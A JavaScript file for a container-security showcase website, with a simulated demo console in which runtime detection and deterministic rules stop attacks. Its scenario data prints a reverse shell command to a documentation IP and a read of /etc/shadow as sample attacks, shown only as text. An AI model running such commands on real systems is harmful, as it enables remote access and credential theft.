/* Secure Container Sandbox — Showcase Website | Vanilla JavaScript */

"use strict";

/* Footer year */
document.getElementById("year").textContent = new Date().getFullYear();

/* Navbar scroll state */
const navbar = document.getElementById("navbar");
window.addEventListener("scroll", () => {
  navbar.classList.toggle("scrolled", window.scrollY > 20);
});

/* Mobile menu */
const hamburger = document.getElementById("hamburger");
const navLinks = document.getElementById("nav-links");

hamburger.addEventListener("click", () => {
  const open = navLinks.classList.toggle("open");
  hamburger.classList.toggle("open", open);
  hamburger.setAttribute("aria-expanded", String(open));
});

navLinks.querySelectorAll("a").forEach((link) => {
  link.addEventListener("click", () => {
    navLinks.classList.remove("open");
    hamburger.classList.remove("open");
    hamburger.setAttribute("aria-expanded", "false");
  });
});

/* Scroll reveal */
const revealObserver = new IntersectionObserver(
  (entries) => {
    entries.forEach((entry) => {
      if (entry.isIntersecting) {
        entry.target.classList.add("visible");
        revealObserver.unobserve(entry.target);
      }
    });
  },
  { threshold: 0.12 }
);
document.querySelectorAll(".reveal").forEach((el) => revealObserver.observe(el));

/* Hero stat counters */
function countUp(el) {
  const target = parseInt(el.dataset.count, 10);
  const duration = 1200;
  const start = performance.now();
  function tick(now) {
    const progress = Math.min((now - start) / duration, 1);
    const eased = 1 - Math.pow(1 - progress, 3);
    el.textContent = Math.round(target * eased) + (target === 100 ? "%" : "");
    if (progress < 1) requestAnimationFrame(tick);
  }
  requestAnimationFrame(tick);
}

const statObserver = new IntersectionObserver(
  (entries) => {
    entries.forEach((entry) => {
      if (entry.isIntersecting) {
        countUp(entry.target);
        statObserver.unobserve(entry.target);
      }
    });
  },
  { threshold: 0.6 }
);
document.querySelectorAll(".stat-num").forEach((el) => statObserver.observe(el));

/* Demo: simulated detection -> response pipeline.
   Front-end simulation only. Module 5 response is depicted as deterministic,
   rule-based enforcement. Module 7 AI is advisory-only and never enforces. */
const demoConsole = document.getElementById("demo-console");
const demoVerdict = document.getElementById("demo-verdict");

const SCENARIOS = {
  "reverse-shell": {
    label: "Reverse Shell Attempt",
    steps: [
      { type: "info", text: "[workload] sh -c 'bash -i >& /dev/tcp/203.0.113.7/4444 0>&1'" },
      { type: "detect", text: "[falco] WARNING Suspicious outbound shell detected (container=sandbox-demo, user=root)" },
      { type: "info", text: "[pipeline] Event captured and correlated -> workload=sandbox-demo" },
      { type: "info", text: "[pipeline] Evaluating deterministic response rules (rule-set v1) ..." },
      { type: "response", text: "[response] MATCH: rule 'deny-reverse-shell' -> ENFORCE: terminate workload" },
      { type: "response", text: "[response] Workload 'sandbox-demo' terminated - threat contained" },
      { type: "ok", text: "[archival] Event + response action archived to AWS / logged to CloudWatch" },
      { type: "ok", text: "[ai-advisory] AI generates advisory summary for analyst review (advisory only - no enforcement)" }
    ],
    verdict: { text: "RESULT: Threat contained - deterministic rule 'deny-reverse-shell' enforced.", cls: "verdict-blocked" }
  },
  "sensitive-read": {
    label: "Sensitive File Read",
    steps: [
      { type: "info", text: "[workload] cat /etc/shadow" },
      { type: "detect", text: "[falco] WARNING Read of sensitive file outside allowed set (container=sandbox-demo)" },
      { type: "info", text: "[pipeline] Event captured and correlated -> workload=sandbox-demo" },
      { type: "info", text: "[pipeline] Evaluating deterministic response rules (rule-set v1) ..." },
      { type: "response", text: "[response] MATCH: rule 'deny-sensitive-read' -> ENFORCE: kill offending process + alert" },
      { type: "response", text: "[response] Offending process terminated - workload retained under watch" },
      { type: "ok", text: "[archival] Event + response action archived to AWS / logged to CloudWatch" },
      { type: "ok", text: "[ai-advisory] AI provides advisory context for analyst investigation (advisory only - no enforcement)" }
    ],
    verdict: { text: "RESULT: Rule 'deny-sensitive-read' enforced - offending process terminated.", cls: "verdict-blocked" }
  },
  "normal": {
    label: "Normal Workload",
    steps: [
      { type: "info", text: "[workload] python3 app.py --serve --port 8080" },
      { type: "info", text: "[falco] Runtime activity within expected behavioural baseline" },
      { type: "info", text: "[pipeline] No rule matches - no response action required" },
      { type: "ok", text: "[archival] Routine events logged to CloudWatch (observability layer)" },
      { type: "ok", text: "[ai-advisory] AI may offer advisory observations for review (advisory only - no enforcement)" }
    ],
    verdict: { text: "RESULT: No threats detected - workload continues running normally.", cls: "verdict-safe" }
  }
};

const LINE_CLASS = { info: "console-info", detect: "console-detect", response: "console-response", ok: "console-ok" };

function appendLine(text, type) {
  const line = document.createElement("div");
  line.className = "console-line " + (LINE_CLASS[type] || "console-muted");
  line.textContent = text;
  demoConsole.appendChild(line);
  demoConsole.scrollTop = demoConsole.scrollHeight;
}

let demoRunning = false;

function runScenario(key) {
  if (demoRunning) return;
  const scenario = SCENARIOS[key];
  if (!scenario) return;

  demoRunning = true;
  demoVerdict.textContent = "";
  demoVerdict.className = "demo-verdict";

  appendLine("", "muted");
  appendLine("$ Starting simulation: " + scenario.label, "muted");

  let i = 0;
  const stepDelay = 650;

  (function next() {
    if (i < scenario.steps.length) {
      const step = scenario.steps[i++];
      appendLine(step.text, step.type);
      setTimeout(next, stepDelay);
    } else {
      demoVerdict.textContent = scenario.verdict.text;
      demoVerdict.classList.add(scenario.verdict.cls);
      demoRunning = false;
    }
  })();
}

document.querySelectorAll(".demo-btn").forEach((btn) => {
  btn.addEventListener("click", () => runScenario(btn.dataset.scenario));
});

document.getElementById("demo-clear").addEventListener("click", () => {
  if (demoRunning) return;
  demoConsole.innerHTML = '<div class="console-line console-muted">$ Console cleared. Run a scenario above.</div>';
  demoVerdict.textContent = "";
  demoVerdict.className = "demo-verdict";
});
